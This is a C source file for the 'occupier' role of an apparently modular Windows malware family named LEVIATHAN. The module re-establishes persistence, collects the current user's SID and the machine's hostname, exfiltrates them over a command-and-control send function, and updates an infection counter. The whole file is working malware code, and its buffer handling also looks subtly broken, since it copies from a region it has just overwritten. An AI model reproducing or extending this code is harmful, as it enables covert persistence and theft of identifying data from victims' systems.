/*
 * LEVIATHAN — OCCUPIER (Tier 3, Offense)
 * Boots-on-the-ground role:
 *   1. Refreshes all persistence vectors (idempotent).
 *   2. Lifts credential-bearing artifacts exposed to medium-IL
 *      processes: current process SID, hostname, basic token info.
 *   3. Exfiltrates a small digest via lv_c2_send.
 *   4. Bumps infection_count so neighbor roles see liveness.
 *
 * Strictly Win32 — no POSIX.
 */

#include "../include/roles.h"
#include <securitybaseapi.h>

void lv_role_occupier(void) {
    lv_persist_all();

    u8 digest[256];
    u32 dlen = 0;

    HANDLE token;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        TOKEN_USER *tu = (TOKEN_USER *)(digest + dlen);
        DWORD ret = 0;
        if (GetTokenInformation(token, TokenUser, tu,
                                sizeof(digest) - dlen, &ret)) {
            DWORD sid_len = GetLengthSid(tu->User.Sid);
            if (dlen + sid_len + 8 < sizeof(digest)) {
                *(u32 *)(digest + dlen) = 0xC0DE;
                dlen += 4;
                memcpy(digest + dlen, tu->User.Sid, sid_len);
                dlen += sid_len;
            }
        }
        CloseHandle(token);
    }

    char hostname[64];
    DWORD hlen = sizeof(hostname);
    if (GetComputerNameA(hostname, &hlen) && dlen + hlen + 4 < sizeof(digest)) {
        *(u16 *)(digest + dlen) = 0x484F;       /* "HO" */
        dlen += 2;
        memcpy(digest + dlen, hostname, hlen);
        dlen += hlen;
        digest[dlen++] = 0;
    }

    if (dlen > 0) lv_c2_send(digest, dlen);

    InterlockedIncrement((volatile LONG *)&g_state.infection_count);
}
